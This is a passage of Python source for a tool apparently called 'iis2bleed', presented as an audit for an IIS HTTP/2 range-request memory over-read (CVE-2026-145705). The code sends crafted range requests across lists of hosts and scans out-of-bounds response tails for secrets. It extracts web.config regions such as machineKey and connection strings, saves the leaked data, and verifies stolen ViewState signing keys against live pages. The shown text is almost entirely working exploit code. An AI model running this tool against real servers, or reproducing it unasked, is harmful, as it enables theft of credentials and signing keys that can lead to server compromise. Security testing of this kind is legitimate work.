        file_candidates = [f"{base_dir}/{name}" for name in short_names]
        expect_markers = [
            b"<configuration", b"<machineKey",
            b"<connectionStrings", b"<system.web",
        ]
        log(f"[*] Target file: web.config under {base_dir or '/'} — "
            f"request candidates: {file_candidates}")

    vehicles = (["/" + args.vehicle.lstrip("/")] if args.vehicle
                else list(WELL_KNOWN_VEHICLES))
    log(f"[*] Vehicle candidates: {vehicles}\n")
    return TargetPlan(
        tuple(file_candidates), tuple(expect_markers), tuple(vehicles))


def new_target_result(host, port):
    return {
        "target": f"{host}:{port}",
        "vulnerable_signature": False,
        "target_marker_observed": False,
        "viewstate_signing_key_verified": False,
        "application_path_validated": False,
        "command_execution_tested": False,
        "rce_ready": False,
        "leaks": {},
        "findings": [],
        "samples": [],
        "machine_key_assessments": [],
        "key_validation": [],
        "file_region_samples": [],
        "file_regions": [],
        "vehicles_tried": [],
    }


def record_sample(result, args, vehicle, n, size, part_index,
                  stale, evidence, expect_markers):
    tail = stale["data"][-n:]
    sample = {
        "vehicle": vehicle,
        "n": n,
        "part_index": part_index,
        "public_prefix_length": size - n,
        "out_of_bounds_tail_length": len(tail),
        "out_of_bounds_tail_sha256": sha256_hex(tail),
        "evidence": evidence,
    }
    result["samples"].append(sample)
    log(f"[!] Exact stale-count primitive: bytes {n}-{n - 2}/{size}; "
        f"scanning only the final {len(tail)}-byte out-of-bounds tail")

    seen_findings = set()
    for hit in scan_secrets(tail):
        name, value = hit["name"], hit["value"]
        finding_key = (name, value)
        if finding_key in seen_findings:
            continue
        seen_findings.add(finding_key)
        shown = value.decode("utf-8", "replace")
        log(f"    [+] {name} at tail+{hit['offset']}: {shown[:200]}")
        values = result["leaks"].setdefault(name, [])
        if shown not in values:
            values.append(shown)
        result["findings"].append({
            "vehicle": vehicle,
            "n": n,
            "offset_in_tail": hit["offset"],
            "name": name,
            "value": shown,
        })

    for assessment in assess_machine_keys(tail):
        assessment.update({"vehicle": vehicle, "n": n})
        result["machine_key_assessments"].append(assessment)
        if assessment["explicit_key_pair_candidate"]:
            log("    [i] Explicit syntactic machine-key pair candidate found; "
                "not yet validated against the application "
                "(see --verify-page).")
        else:
            log("    [i] machineKey element presence only; no explicit "
                "validated key pair and no RCE conclusion.")

    found_markers = [marker for marker in expect_markers if marker in tail]
    if found_markers:
        result["target_marker_observed"] = True
        regions, seen_regions = [], set()
        for marker in found_markers:
            for region in extract_file_regions(tail, marker):
                if region not in seen_regions:
                    seen_regions.add(region)
                    regions.append(region)
        result["file_region_samples"].append({
            "vehicle": vehicle,
            "n": n,
            "markers": [
                marker.decode("utf-8", "replace")
                for marker in found_markers
            ],
            "regions": [region.decode("latin1") for region in regions],
        })
        result["file_regions"].extend(
            region.decode("latin1") for region in regions)
        log("    [+] Requested target marker found in this tail")

        if args.save_file and regions:
            file_path = per_sample_path(
                args.save_file, vehicle, n, default_ext=".txt")
            with open(file_path, "w", encoding="utf-8") as output:
                output.write("\n".join(
                    region.decode("latin1") for region in regions))
            sample["saved_file"] = file_path
            log(f"    [*] Independent extracted region saved: {file_path}")

    if args.save_leak:
        tail_path = per_sample_path(
            args.save_leak, vehicle, n, default_ext=".bin")
        with open(tail_path, "wb") as output:
            output.write(tail)
        sample["saved_tail"] = tail_path
        log(f"    [*] Independent tail saved: {tail_path}")


def sweep_vehicle(cli, result, args, vehicle, vehicle_body, expect_markers):
    size = len(vehicle_body)
    stats = {
        "reqs": 0, "ok206": 0, "stale": 0,
        "reset": 0, "err": 0, "no206": 0,
    }
    for n in N_SWEEP:
        if n >= size:
            continue
        stats["reqs"] += 1
        try:
            response = over_read(cli, vehicle, vehicle_body, n)
        except StreamReset as error:
            stats["reset"] += 1
            if args.verbose:
                log(f"    N={n}: {error}")
            continue
        except (H2Error, OSError) as error:
            stats["err"] += 1
            return stats, str(error)

        status, parts, index, stale, evidence, rejection = response
        if status != 206:
            stats["no206"] += 1
            if args.verbose:
                log(f"    N={n}: HTTP {status}; no vulnerability conclusion")
            continue
        stats["ok206"] += 1

        if args.verbose:
            log(f"    N={n}: 206, {len(parts or [])} part(s)")
            for part_number, part in enumerate(parts or [], 1):
                if part["range"]:
                    start, end, total = part["range"]
                    log(f"      part {part_number}: bytes {start}-{end}/{total} "
                        f"({len(part['data'])} B)")

        if stale is None:
            if args.verbose:
                log(f"      no exact request-bound wrapped range: {rejection}")
            continue

        stats["stale"] += 1
        result["vulnerable_signature"] = True
        record_sample(
            result, args, vehicle, n, size, index,
            stale, evidence, expect_markers)

    return stats, None


def run_vehicle_trial(cli, result, args, vehicle, plan):
    report = {
        "path": vehicle,
        "qualified": False,
        "placement": [],
    }
    try:
        size, vehicle_body, reason, headers, cache_statuses = \
            prepare_vehicle(cli, vehicle)
    except StreamReset as error:
        report["reason"] = str(error)
        log(f"[-] {vehicle}: qualification reset ({error})")
        return VehicleTrialOutcome(TrialState.SKIPPED, report)
    except (H2Error, OSError) as error:
        report["reason"] = str(error)
        return VehicleTrialOutcome(TrialState.INCONCLUSIVE, report)

    if size is None:
        report["reason"] = reason
        log(f"[-] {vehicle}: unsuitable ({reason})")
        return VehicleTrialOutcome(TrialState.SKIPPED, report)

    report.update({
        "qualified": True,
        "size": size,
        "cache_statuses": cache_statuses,
        "vehicle_sha256": sha256_hex(vehicle_body),
    })
    log(f"[+] Vehicle: {vehicle} ({size} bytes, {size // 1024} KB)")
    log(f"    Qualified/cached in one ordered two-hit sequence: "
        f"{cache_statuses}")
    _interesting, hints = diag_line(headers)
    if hints:
        log(f"    PROXY/CDN hints: {', '.join(hints)}")

    try:
        for candidate in plan.file_candidates:
            statuses = pull_config_behind(cli, candidate.lstrip("/"))
            report["placement"].append({
                "path": candidate,
                "statuses": statuses,
            })
            log(f"    GET /{candidate.lstrip('/')} x2 -> {statuses}")
    except (H2Error, OSError) as error:
        report["reason"] = str(error)
        return VehicleTrialOutcome(TrialState.INCONCLUSIVE, report)

    stats, error = sweep_vehicle(
        cli, result, args, vehicle, vehicle_body, plan.expect_markers)
    report["sweep"] = stats
    log(f"    Sweep statistics: {stats['reqs']} requests — "
        f"{stats['ok206']}x 206 ({stats['stale']}x exact wrapped), "
        f"{stats['no206']}x without 206, {stats['reset']}x RST, "
        f"{stats['err']}x connection errors")

    if error:
        report["reason"] = error
        return VehicleTrialOutcome(TrialState.INCONCLUSIVE, report)
    if stats["stale"]:
        if result["target_marker_observed"]:
            log("[+] Primitive observed and requested target marker found "
                "in an out-of-bounds tail.")
        else:
            log("[i] Primitive observed, but no requested target marker was "
                "found. Alias/cache/heap placement or the tested over-read "
                "distances did not expose the requested target.")
        return VehicleTrialOutcome(TrialState.CONFIRMED, report)
    if stats["ok206"]:
        log("    [i] HTTP 206 without an exact request-bound wrapped range is "
            "inconclusive: fixed/normalized behavior, interposition, or a "
            "different response builder are possible. This is not an "
            "8.3-name diagnosis.")
    else:
        log("    [i] No 206 range response was produced; the route or "
            "response builder is inconclusive.")
    log("")
    return VehicleTrialOutcome(TrialState.COMPLETE, report)


def report_http2_failure(host, port, tls, insecure, error):
    log(f"[-] No HTTP/2 to the target:\n{error}")
    status, headers = h1_probe(host, port, tls, insecure=insecure)
    log(f"[i] HTTP/1.1 counter-probe: {status}")
    for name in ("server", "alt-svc", "x-powered-by", "via"):
        if name in headers:
            log(f"    {name}: {headers[name][:80]}")
    if "alt-svc" in headers and "h3" in headers["alt-svc"]:
        log("[i] Alt-Svc advertises HTTP/3; this client does not cover QUIC.")
    return {"target": f"{host}:{port}", "http2": False}, 2


def probe_target(client, host, port, base_path):
    status, headers, _body = client.request(base_path)
    log(f"[+] HTTP/2 active — GET {base_path} -> {status}")
    interesting, _proxy_hints = diag_line(headers)
    if interesting:
        log("[i] Headers: " + ", ".join(
            f"{name}={value[:60]}"
            for name, value in interesting.items()))
    return {
        "target": f"{host}:{port}",
        "probe_only": True,
        "http2": True,
        "status": status,
    }, 0


def execute_target_plan(client, result, args, plan):
    for vehicle in plan.vehicles:
        outcome = run_vehicle_trial(
            client, result, args, vehicle, plan)
        result["vehicles_tried"].append(outcome.report)
        if outcome.state is TrialState.INCONCLUSIVE:
            result["trial_inconclusive"] = True
            result["inconclusive_reason"] = outcome.report["reason"]
            break
        if outcome.state is TrialState.CONFIRMED:
            break


def log_target_result(result):
    if result["vulnerable_signature"]:
        marker_status = (
            "observed" if result["target_marker_observed"]
            else "not observed")
        log(f"[+] Confirmed primitive; requested target marker "
            f"{marker_status}.")
    elif result.get("trial_inconclusive"):
        log("[-] Trial inconclusive after a connection error. A reconnect "
            "cannot restore the server cache/heap snapshot, so no retry "
            "was made.")
    else:
        log("[-] No exact request-bound wrapped range with the tested "
            "vehicles/N values. HTTP 206 alone is not a vulnerability "
            "conclusion.")


def run_target(target, args):
    """Run the complete chain against one target. Returns (result, code)."""
    parsed = urlsplit(
        target if "//" in target else "//" + target, scheme="https")
    tls = parsed.scheme == "https"
    host = parsed.hostname
    port = parsed.port or (443 if tls else 80)
    base_path = parsed.path or "/"

    log(f"\n[*] iis2bleed audit (CVE-2026-145705) — {host}:{port} "
        f"({'TLS/h2' if tls else 'h2c'})")
    try:
        client = H2Client(
            host, port, tls=tls, timeout=args.timeout,
            insecure=args.insecure, max_body=args.max_body)
    except H2Error as error:
        return report_http2_failure(
            host, port, tls, args.insecure, error)

    try:
        if args.probe:
            return probe_target(client, host, port, base_path)

        log("[+] HTTP/2 active; starting one ordered trial per vehicle")
        result = new_target_result(host, port)
        execute_target_plan(
            client, result, args, build_target_plan(args, base_path))
        if args.verify_page:
            validate_leaked_keys(result, args, host, port, tls)
        log_target_result(result)

        if args.json:
            with open(args.json, "w", encoding="utf-8") as output:
                json.dump(result, output, indent=2)
        return result, (0 if result["vulnerable_signature"] else 1)
    finally:
        client.close()


# --------------------------------------------------------------------------
# Multi-host driver
# --------------------------------------------------------------------------

def per_host_path(path, target):
    """Derive an output file per host (with multiple targets): leak.bin ->
    leak_<fqdn>.bin."""
    if not path:
        return None
    u = urlsplit(target if "//" in target else "//" + target, scheme="https")
    safe = re.sub(r"[^A-Za-z0-9._-]", "_", f"{u.hostname}{u.port or ''}")
    root, ext = os.path.splitext(path)
    return f"{root}_{safe}{ext or ''}"


def per_sample_path(path, vehicle, n, default_ext=".bin"):
    """Keep every (vehicle, N) out-of-bounds tail in its own file."""
    root, ext = os.path.splitext(path)
    safe = re.sub(r"[^A-Za-z0-9._-]", "_", vehicle.strip("/")) or "vehicle"
    return f"{root}_{safe}_N{n}{ext or default_ext}"


def load_hosts_file(path):
    hosts = []
    with open(path) as f:
        for ln in f:
            ln = ln.strip()
            if ln and not ln.startswith("#"):
                hosts.append(ln)
    return hosts


def build_parser():
    parser = argparse.ArgumentParser(
        description="Bounded HTTP/2 assessment for CVE-2026-145705. "
                    "Multiple targets: positional and/or via --hosts FILE.")
    parser.add_argument(
        "targets", nargs="*",
        help="one or more targets, e.g. https://a/ https://b/")
    parser.add_argument(
        "--hosts", metavar="FILE",
        help="file with target URLs, one per line ('#' = comment)")
    parser.add_argument(
        "--probe", action="store_true",
        help="only check whether the targets speak HTTP/2")
    parser.add_argument(
        "--vehicle",
        help="fix the vehicle path (well-known candidates otherwise)")
    parser.add_argument(
        "--shortname", default=None,
        help="8.3 short name of web.config (default: WEB~1.CON)")
    parser.add_argument(
        "--json", metavar="FILE",
        help="save the result as JSON (one file per host for multiple targets)")
    parser.add_argument(
        "--file", metavar="PATH[,PATH...]",
        help="target files, comma-separated; default: web.config")
    parser.add_argument(
        "--expect", metavar="TEXT",
        help="marker expected only in an out-of-bounds tail")
    parser.add_argument(
        "--save-file", metavar="FILE",
        help="save each extracted region separately by host, vehicle and N")
    parser.add_argument(
        "--save-leak", metavar="FILE",
        help="save each validated tail separately by host, vehicle and N")
    parser.add_argument(
        "--verbose", action="store_true",
        help="log every sweep request and Content-Range part")
    parser.add_argument(
        "--verify-page", metavar="PATH",
        help="ASP.NET page of the same application; a leaked validationKey "
             "is checked against its signed __VIEWSTATE (read-only GET)")
    parser.add_argument(
        "--insecure", action="store_true",
        help="disable TLS certificate verification")
    parser.add_argument(
        "--timeout", type=float, default=15.0,
        help="per-request wall-clock timeout (default: 15 seconds)")
    parser.add_argument(
        "--max-body", type=int, default=1024 * 1024,
        help="maximum buffered response body (default: 1 MiB)")
    return parser


def validate_args(parser, args):
    if args.timeout <= 0:
        parser.error("--timeout must be positive")
    if args.max_body < 576 * 1024:
        parser.error("--max-body must be at least 589824")
    if args.shortname and not re.fullmatch(
            r"[A-Za-z0-9_!#$%&(){}@^`~'-]{1,8}"
            r"(?:\.[A-Za-z0-9_!#$%&(){}@^`~'-]{1,3})?",
            args.shortname):
        parser.error("--shortname must be a single valid 8.3-style name")


def collect_hosts(parser, args):
    hosts = list(args.targets)
    if args.hosts:
        try:
            hosts.extend(load_hosts_file(args.hosts))
        except OSError as error:
            parser.error(f"--hosts {args.hosts}: {error}")
    if not hosts:
        parser.error("specify at least one target (positional or --hosts FILE)")
    return hosts


def target_args(args, target, multi):
    if not multi:
        return args
    options = Namespace(**vars(args))
    options.json = per_host_path(args.json, target)
    options.save_leak = per_host_path(args.save_leak, target)
    options.save_file = per_host_path(args.save_file, target)
    return options


def run_targets(hosts, args):
    multi = len(hosts) > 1
    if multi:
        log(f"[*] {len(hosts)} targets loaded")

    summary = []
    for target in hosts:
        try:
            result, code = run_target(
                target, target_args(args, target, multi))
        except KeyboardInterrupt:
            raise
        except Exception as error:  # noqa: BLE001 - isolate per target
            log(f"[!] Error on {target}: {error}")
            result, code = {"target": target, "error": str(error)}, 1
        summary.append((target, result, code))
    return summary


def result_status(result):
    if result.get("error"):
        return f"ERROR: {result['error'][:60]}"
    if result.get("probe_only"):
        return "HTTP/2 active" if result.get("http2") else "no HTTP/2"
    if result.get("http2") is False:
        return "no HTTP/2 (not reachable via this route)"
    if result.get("viewstate_signing_key_verified"):
        return "VULNERABLE — machineKey leaked; live signing key verified"
    if result.get("file_regions"):
        return "VULNERABLE — target file leaked"
    if result.get("leaks"):
        keys = ", ".join(sorted(result["leaks"]))
        return f"VULNERABLE — secrets: {keys}"
    if result.get("vulnerable_signature"):
        return "VULNERABLE — stale-slot signature (memory disclosure)"
    return "no leak (details in the run log)"


def summarize(summary, probe_only):
    log("\n[=] SUMMARY " + "=" * 50)
    for target, result, _code in summary:
        log(f"    {target:<60} {result_status(result)}")

    if probe_only:
        return 0 if all(code == 0 for _, _, code in summary) else 1

    vulnerable = sum(
        1 for _, result, _ in summary
        if result.get("vulnerable_signature")
        or result.get("file_regions")
        or result.get("leaks")
    )
    log(f"[=] {vulnerable}/{len(summary)} target(s) "
        "with a confirmed over-read finding")
    verified = sum(1 for _, result, _ in summary
                   if result.get("viewstate_signing_key_verified"))
    if verified:
        log(f"[!] {verified} target(s) leaked a machineKey whose signing "
            "role was then verified against the live application. Rotate "
            "those keys: the patch stops the leak but cannot un-leak a key.")
    if any(result.get("http2") is False for _, result, _ in summary):
        log("[i] Hosts without HTTP/2 are not reachable via this route.")
    return 0 if vulnerable else 1


def main():
    parser = build_parser()
    args = parser.parse_args()
    validate_args(parser, args)
    hosts = collect_hosts(parser, args)
    return summarize(run_targets(hosts, args), args.probe)


if __name__ == "__main__":
    sys.exit(main())
